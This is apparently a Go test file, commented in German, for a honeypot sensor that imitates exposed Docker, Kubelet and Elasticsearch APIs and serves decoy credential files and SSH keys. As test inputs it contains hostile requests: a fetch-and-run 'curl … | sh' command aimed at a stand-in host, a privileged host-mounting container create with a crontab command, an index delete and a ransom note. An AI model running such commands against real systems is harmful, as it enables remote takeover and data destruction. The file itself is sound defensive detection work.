package honeypot

import (
	"archive/zip"
	"bytes"
	"compress/gzip"
	"crypto/tls"
	"encoding/base64"
	"encoding/pem"
	"io"
	"net/http"
	"regexp"
	"strings"
	"testing"
	"time"

	"golang.org/x/crypto/ssh"
)

// Offene Docker-API: Lese-Aufrufe mit festem Bestand, create/start/exec werden bestaetigt und nur erfasst.
func TestSensorDocker(t *testing.T) {
	p := sensorFreePort(t)
	_, rec := sensorStart(t, Config{Services: []Service{{SvcHTTP, p, "docker"}}, Seed: "docker-1"})
	cl := &http.Client{Timeout: 5 * time.Second}
	base := "http://" + sensorAddrOf(p)
	js := map[string]string{"Content-Type": "application/json"}

	code, body, h := sensorGet(t, cl, "GET", base+"/_ping", "x", "", nil)
	if code != 200 || body != "OK" || !regexp.MustCompile(`^1\.4\d$`).MatchString(h.Get("Api-Version")) || !strings.HasPrefix(h.Get("Server"), "Docker/") {
		t.Fatalf("_ping: %d %q %v", code, body, h)
	}
	code, body, _ = sensorGet(t, cl, "GET", base+"/v1.41/version", "x", "", nil)
	if code != 200 || !strings.Contains(body, `"ApiVersion":"`+h.Get("Api-Version")+`"`) || !strings.Contains(body, `"Os":"linux"`) {
		t.Fatalf("version: %d %q", code, body)
	}
	code, body, _ = sensorGet(t, cl, "GET", base+"/containers/json", "x", "", nil)
	if code != 200 || !strings.Contains(body, `"Names":["/web"]`) || strings.Count(body, `"State":"running"`) != 3 {
		t.Fatalf("containers: %d %q", code, body)
	}
	e := rec.wait(t, func(e Event) bool { return e.Path == "/containers/json" })
	if e.Kind != KindHTTPExploit || strings.Contains(e.Detail, "docker=") { // bekannter Exploit-Pfad, aber kein schreibender Aufruf
		t.Fatalf("lesen: %+v", e)
	}
	e = rec.wait(t, func(e Event) bool { return e.Path == "/v1.41/version" })
	if e.Page != "docker" {
		t.Fatalf("page: %+v", e)
	}
	for _, path := range []string{"/info", "/images/json", "/networks", "/volumes", "/containers/abc/json"} {
		if code, body, _ = sensorGet(t, cl, "GET", base+path, "x", "", nil); code != 200 || !strings.HasPrefix(body, "{") && !strings.HasPrefix(body, "[") {
			t.Errorf("%s: %d %q", path, code, body)
		}
	}
	if code, body, _ = sensorGet(t, cl, "GET", base+"/", "x", "", nil); code != 404 || !strings.Contains(body, "page not found") {
		t.Fatalf("/: %d %q", code, body)
	}

	// der uebliche Ablauf eines Miner-Bots: Image holen, Container mit Host-Verzeichnis anlegen, starten
	code, body, _ = sensorGet(t, cl, "POST", base+"/v1.41/images/create?fromImage=alpine&tag=latest", "x", "", nil)
	if code != 200 || !strings.Contains(body, "Pulling from alpine") {
		t.Fatalf("pull: %d %q", code, body)
	}
	e = rec.wait(t, func(e Event) bool { return strings.Contains(e.Detail, "docker=pull") })
	if e.Kind != KindHTTPExploit || !strings.Contains(e.Detail, "image=alpine:latest") {
		t.Fatalf("pull: %+v", e)
	}
	create := `{"Image":"alpine","Cmd":["sh","-c","echo x, y | crontab -"],"HostConfig":{"Binds":["/:/mnt"],"Privileged":true,"NetworkMode":"host"}}`
	code, body, _ = sensorGet(t, cl, "POST", base+"/containers/create", "x", create, js)
	m := regexp.MustCompile(`^\{"Id":"([0-9a-f]{64})","Warnings":\[\]\}\n$`).FindStringSubmatch(body)
	if code != 201 || m == nil {
		t.Fatalf("create: %d %q", code, body)
	}
	e = rec.wait(t, func(e Event) bool { return strings.Contains(e.Detail, "docker=create") })
	if e.Kind != KindHTTPExploit || !strings.Contains(e.Detail, "docker=create,image=alpine,privileged,hostnet,bind=/:/mnt,cmd=sh -c echo x; y | crontab -") ||
		!strings.Contains(e.Detail, "sha=") {
		t.Fatalf("create: %+v", e)
	}
	if code, _, _ = sensorGet(t, cl, "POST", base+"/containers/"+m[1]+"/start", "x", "", nil); code != 204 {
		t.Fatalf("start: %d", code)
	}
	e = rec.wait(t, func(e Event) bool { return strings.Contains(e.Detail, "docker=start") })
	if e.Kind != KindHTTPExploit {
		t.Fatalf("start: %+v", e)
	}
	code, body, _ = sensorGet(t, cl, "POST", base+"/containers/"+m[1]+"/exec", "x", `{"Cmd":["id"]}`, js)
	if code != 201 || !strings.Contains(body, `"Id":"`) {
		t.Fatalf("exec: %d %q", code, body)
	}
	rec.wait(t, func(e Event) bool { return strings.Contains(e.Detail, "docker=exec,cmd=id") })
	if code, _, _ = sensorGet(t, cl, "DELETE", base+"/containers/"+m[1], "x", "", nil); code != 204 {
		t.Fatalf("delete: %d", code)
	}
	rec.wait(t, func(e Event) bool { return strings.Contains(e.Detail, "docker=delete") })

	// Version je Sensor stabil, nicht ueberall gleich
	seen := map[string]bool{}
	for _, seed := range []string{"a", "b", "c", "d", "e", "f", "g", "h"} {
		v, _, _, _ := newSensorIdent(seed, "", nil).dockerVersion()
		seen[v] = true
	}
	if len(seen) < 2 {
		t.Fatalf("docker-Versionen: %v", seen)
	}
}

// Kubelet mit anonymem Zugriff: /pods, /healthz; Ausfuehren im Pod wird nur erfasst.
func TestSensorKubelet(t *testing.T) {
	p := sensorFreePort(t)
	_, rec := sensorStart(t, Config{Services: []Service{{SvcHTTPS, p, "kubelet"}}, Seed: "kube-1"})
	cl := &http.Client{Timeout: 5 * time.Second, Transport: &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}}
	base := "https://" + sensorAddrOf(p)

	code, body, h := sensorGet(t, cl, "GET", base+"/healthz", "x", "", nil)
	if code != 200 || body != "ok" || h.Get("Server") != "" {
		t.Fatalf("healthz: %d %q %v", code, body, h)
	}
	code, body, _ = sensorGet(t, cl, "GET", base+"/pods", "x", "", nil)
	if code != 200 || !strings.Contains(body, `"kind":"PodList"`) || !strings.Contains(body, `"namespace":"kube-system"`) {
		t.Fatalf("pods: %d %q", code, body)
	}
	e := rec.wait(t, func(e Event) bool { return e.Path == "/pods" })
	if e.Kind != KindHTTPScan || e.Page != "kubelet" || !strings.HasPrefix(e.Fingerprint, "ja4:") {
		t.Fatalf("pods: %+v", e)
	}
	code, body, _ = sensorGet(t, cl, "POST", base+"/run/default/web-1/web", "x", "cmd=curl+http%3A%2F%2Fx.example%2Fa.sh%7Csh",
		map[string]string{"Content-Type": "application/x-www-form-urlencoded"})
	if code != 200 || body != "" {
		t.Fatalf("run: %d %q", code, body)
	}
	e = rec.wait(t, func(e Event) bool { return strings.Contains(e.Detail, "kubelet=run") })
	if e.Kind != KindHTTPRCE || !strings.Contains(e.Detail, "pod=default/web-1/web,cmd=curl http://x.example/a.sh|sh") { // Befehl mit Pipe: OWASP rce
		t.Fatalf("run: %+v", e)
	}
	sensorGet(t, cl, "GET", base+"/exec/default/web-1/web?command=id&command=-a&output=1", "x", "", nil)
	rec.wait(t, func(e Event) bool {
		return e.Kind == KindHTTPExploit && strings.Contains(e.Detail, "kubelet=exec,pod=default/web-1/web,cmd=id -a")
	})
	if code, _, _ = sensorGet(t, cl, "GET", base+"/", "x", "", nil); code != 404 {
		t.Fatalf("/: %d", code)
	}
}

// Elasticsearch: Indizes sichtbar; Loeschen und die hinterlegte Notiz werden bestaetigt und erfasst, nichts gespeichert.
func TestSensorElasticWrite(t *testing.T) {
	p := sensorFreePort(t)
	_, rec := sensorStart(t, Config{Services: []Service{{SvcHTTP, p, "elastic"}}, Seed: "es-1"})
	cl := &http.Client{Timeout: 5 * time.Second}
	base := "http://" + sensorAddrOf(p)
	js := map[string]string{"Content-Type": "application/json"}

	code, body, _ := sensorGet(t, cl, "GET", base+"/_cat/indices", "x", "", nil)
	if code != 200 || strings.Count(body, "\n") != 3 || !strings.Contains(body, " customers ") {
		t.Fatalf("_cat/indices: %d %q", code, body)
	}
	code, body, _ = sensorGet(t, cl, "GET", base+"/_cat/indices?format=json", "x", "", nil)
	if code != 200 || !strings.HasPrefix(body, `[{"health":"yellow"`) {
		t.Fatalf("_cat/indices json: %d %q", code, body)
	}
	if code, body, _ = sensorGet(t, cl, "POST", base+"/customers/_search", "x", `{"query":{"match_all":{}}}`, js); code != 200 || !strings.Contains(body, `"hits":[]`) {
		t.Fatalf("_search: %d %q", code, body)
	}
	e := rec.wait(t, func(e Event) bool { return e.Path == "/customers/_search" })
	if e.Kind != KindHTTPScan || strings.Contains(e.Detail, "es=") {
		t.Fatalf("suche: %+v", e)
	}
	if code, body, _ = sensorGet(t, cl, "DELETE", base+"/customers", "x", "", nil); code != 200 || body != `{"acknowledged":true}` {
		t.Fatalf("delete: %d %q", code, body)
	}
	e = rec.wait(t, func(e Event) bool { return strings.Contains(e.Detail, "es=delete") })
	if e.Kind != KindHTTPExploit || !strings.Contains(e.Detail, "es=delete,index=customers") {
		t.Fatalf("delete: %+v", e)
	}
	note := `{"message":"All your data is backed up. Send 0.01 BTC to bc1qexample and mail x@example.org"}`
	code, body, _ = sensorGet(t, cl, "POST", base+"/read_me/_doc", "x", note, js)
	if code != 201 || !strings.Contains(body, `"result":"created"`) || !strings.Contains(body, `"_index":"read_me"`) {
		t.Fatalf("doc: %d %q", code, body)
	}
	e = rec.wait(t, func(e Event) bool { return strings.Contains(e.Detail, "es=doc") })
	if e.Kind != KindHTTPExploit || !strings.Contains(e.Detail, "index=read_me") || !strings.Contains(string(e.Payload), "0.01 BTC") {
		t.Fatalf("doc: %+v", e)
	}
	// bisheriges Verhalten bleibt: Startseite, unbekannter Index
	if code, body, _ = sensorGet(t, cl, "GET", base+"/", "x", "", nil); code != 200 || !strings.Contains(body, "You Know, for Search") {
		t.Fatalf("/: %d %q", code, body)
	}
	if code, body, _ = sensorGet(t, cl, "GET", base+"/nope/_search", "x", "", nil); code != 404 || !strings.Contains(body, "index_not_found_exception") {
		t.Fatalf("unbekannt: %d %q", code, body)
	}
}

// Neue Koeder-Dateien, Koeder-Adresse, Archiv und Koeder-SSH-Schluessel; dazu Fingerabdruck und Body-Hash bei HTTP.
func TestSensorBaitH10(t *testing.T) {
	p, sp := sensorFreePort(t), sensorFreePort(t)
	s, rec := sensorStart(t, Config{Services: []Service{{SvcHTTP, p, ""}, {SvcSSH, sp, ""}}, Seed: "bait-h10"})
	cl := &http.Client{Timeout: 5 * time.Second}
	base := "http://" + sensorAddrOf(p)
	v := s.baitSet().today

	for path, want := range map[string]string{"/.git-credentials": "deploy:" + v["api"] + "@", "/.npmrc": "_authToken=" + v["api"], "/docker-compose.yml": "POSTGRES_PASSWORD: " + v["db"],
		"/app/docker-compose.yml.bak": v["admin"], "/config/database.yml": "password: " + v["db"], "/.kube/config": "token: " + v["api"],
		"/terraform.tfstate": v["db"], "/.docker/config.json": base64.StdEncoding.EncodeToString([]byte("deploy:" + v["api"]))} {
		code, body, _ := sensorGet(t, cl, "GET", base+path, "x", "", nil)
		if code != 200 || !strings.Contains(body, want) {
			t.Errorf("%s: %d %q", path, code, body)
		}
	}
	e := rec.wait(t, func(e Event) bool { return e.Path == "/.docker/config.json" })
	if e.Kind != KindHTTPExploit || !strings.Contains(e.Detail, "bait=dockercfg") || !regexp.MustCompile(`^h1:ge11nn\d\d_[0-9a-f]{12}$`).MatchString(e.Fingerprint) {
		t.Fatalf("%+v", e)
	}

	// Archive: gueltig und mit denselben Werten
	_, body, h := sensorGet(t, cl, "GET", base+"/backup.zip", "x", "", nil)
	zr, err := zip.NewReader(bytes.NewReader([]byte(body)), int64(len(body)))
	if err != nil || len(zr.File) != 3 || h.Get("Content-Type") != "application/zip" {
		t.Fatalf("zip: %v %d %v", err, len(body), h)
	}
	f, _ := zr.File[0].Open()
	env, _ := io.ReadAll(f)
	if zr.File[0].Name != "www/.env" || !strings.Contains(string(env), "DB_PASSWORD="+v["db"]) {
		t.Fatalf("zip .env: %q", env)
	}
	_, body, _ = sensorGet(t, cl, "GET", base+"/db/dump.sql.gz", "x", "", nil)
	gz, err := gzip.NewReader(strings.NewReader(body))
	if err != nil {
		t.Fatal(err)
	}
	if sql, _ := io.ReadAll(gz); !strings.Contains(string(sql), v["admin"]) {
		t.Fatalf("sql.gz: %q", sql)
	}
	if _, body, _ = sensorGet(t, cl, "GET", base+"/www.tar.gz", "x", "", nil); len(body) < 200 || body[:2] != "\x1f\x8b" {
		t.Fatalf("tar.gz: %d", len(body))
	}

	// Koeder-Adresse aus .env: Anmeldeseite, token:used mit adminurl; mit dem Koeder-Passwort ein zweites token:used
	_, body, _ = sensorGet(t, cl, "GET", base+"/.env", "x", "", nil)
	m := regexp.MustCompile(`(?m)^ADMIN_URL=https://127\.0\.0\.1(/manage-[0-9a-f]{8}/)$`).FindStringSubmatch(body)
	if m == nil {
		t.Fatalf(".env: %q", body)
	}
	code, body, _ := sensorGet(t, cl, "GET", base+m[1], "x", "", nil)
	if code != 200 || !strings.Contains(body, "<title>Administration</title>") {
		t.Fatalf("adminurl: %d %q", code, body)
	}
	e = rec.wait(t, func(e Event) bool { return e.Kind == KindTokenUsed && e.Detail == "token=adminurl" })
	if e.Path != m[1] {
		t.Fatalf("%+v", e)
	}
	sensorGet(t, cl, "POST", base+m[1], "x", "username=admin&password="+v["admin"], map[string]string{"Content-Type": "application/x-www-form-urlencoded"})
	rec.wait(t, func(e Event) bool {
		return e.Kind == KindTokenUsed && strings.HasPrefix(e.Detail, "token=admin,issued=")
	})
	e = rec.wait(t, func(e Event) bool { return e.Kind == KindHTTPBrute && e.Password == v["admin"] })
	if !regexp.MustCompile(`(^|,)sha=[0-9a-f]{16}$`).MatchString(e.Detail) || !strings.HasPrefix(e.Fingerprint, "h1:po11") {
		t.Fatalf("login: %+v", e)
	}
	n := rec.count(func(e Event) bool { return e.Detail == "token=adminurl" })
	sensorGet(t, cl, "GET", base+"/manage-00000000/", "x", "", nil)
	rec.wait(t, func(e Event) bool { return e.Path == "/manage-00000000/" })
	if rec.count(func(e Event) bool { return e.Detail == "token=adminurl" }) != n {
		t.Fatal("token:used fuer fremde Adresse")
	}

	// Koeder-SSH-Schluessel: wird an der SSH-Falle am Fingerabdruck erkannt, ein fremder Schluessel nicht
	_, body, _ = sensorGet(t, cl, "GET", base+"/.ssh/id_rsa", "x", "", nil)
	blk, _ := pem.Decode([]byte(body))
	signer, err := ssh.ParsePrivateKey([]byte(body))
	if blk == nil || blk.Type != "OPENSSH PRIVATE KEY" || err != nil {
		t.Fatalf("id_rsa: %v %q", err, body)
	}
	dial := func(sg ssh.Signer) {
		c, err := ssh.Dial("tcp", sensorAddrOf(sp), &ssh.ClientConfig{User: "deploy", Auth: []ssh.AuthMethod{ssh.PublicKeys(sg)},
			HostKeyCallback: ssh.InsecureIgnoreHostKey(), Timeout: 5 * time.Second})
		if err == nil {
			c.Close()
			t.Fatal("Anmeldung mit Schluessel gelang")
		}
	}
	dial(signer)
	day := time.Now().UTC().Format("2006-01-02")
	e = rec.wait(t, func(e Event) bool { return e.Kind == KindTokenUsed && e.Service == SvcSSH })
	if e.Detail != "token=sshkey,issued="+day || e.Username != "deploy" {
		t.Fatalf("%+v", e)
	}
	other, _ := ssh.ParsePrivateKey([]byte(newSensorIdentKeyPEM(t)))
	dial(other)
	rec.wait(t, func(e Event) bool {
		return e.Kind == KindSSHBrute && e.Detail == ssh.FingerprintSHA256(other.PublicKey())
	})
	if rec.count(func(e Event) bool { return e.Kind == KindTokenUsed && e.Service == SvcSSH }) != 1 {
		t.Fatal("token:used fuer fremden Schluessel")
	}

	for path, want := range map[string]string{"/.git-credentials": "gitcred", "/x/.kube/config": "kube", "/compose.yaml": "compose", "/docker-compose.yml.zip": "",
		"/root/.ssh/id_ed25519": "sshkey", "/id_rsa.pub": "", "/backup.tgz": "tgz", "/site.zip": "zip", "/database.yml.old": "dbyml", "/.docker/config.json": "dockercfg",
		"/config.json": "json", "/terraform.tfstate.backup": "tfstate", "/mysql.sql.gz": "sqlgz"} {
		if got := sensorBaitFile(path); got != want {
			t.Errorf("%s: %q, want %q", path, got, want)
		}
	}
}

// newSensorIdentKeyPEM: ein fremder Schluessel (Koeder-Schluessel eines anderen Sensors).
func newSensorIdentKeyPEM(t *testing.T) string {
	t.Helper()
	s2, _ := sensorStart(t, Config{Services: []Service{{SvcHTTP, sensorFreePort(t), ""}}, Seed: "anderer-sensor"})
	return s2.baitSet().keyPEM
}

// Geraete-Rollen: jede Rolle nennt nur bekannte Dienste und Koeder, ohne doppelte Ports, und fuellt das Formular.
func TestRoles(t *testing.T) {
	if len(RoleNames) != len(Roles) {
		t.Fatalf("RoleNames %d, Roles %d", len(RoleNames), len(Roles))
	}
	known := map[string]bool{}
	for _, s := range KnownServices() {
		known[s] = true
	}
	for _, name := range RoleNames {
		sel := Roles[name]
		if len(sel) < 3 {
			t.Errorf("%s: zu wenig Dienste", name)
		}
		seen := map[string]bool{}
		for _, s := range sel {
			k := PersonaKey(string(svcProto(s.Service)), s.Port)
			if !known[s.Service] || seen[k] || s.Page != "" && !strings.Contains(","+strings.Join(Pages, ",")+",", ","+s.Page+",") {
				t.Errorf("%s: %+v", name, s)
			}
			seen[k] = true
		}
		var f catForm
		if !f.preset(name, catStates{}) || len(f.services()) != len(sel) {
			t.Errorf("%s: Formular %v", name, f.services())
		}
		c := ModuleConfig{Profile: ProfileStandard}
		selectionConfig(&c, f.services())
		if c.Profile != ProfileCustom {
			t.Errorf("%s: gespeichert als %s", name, c.Profile)
		}
	}
}
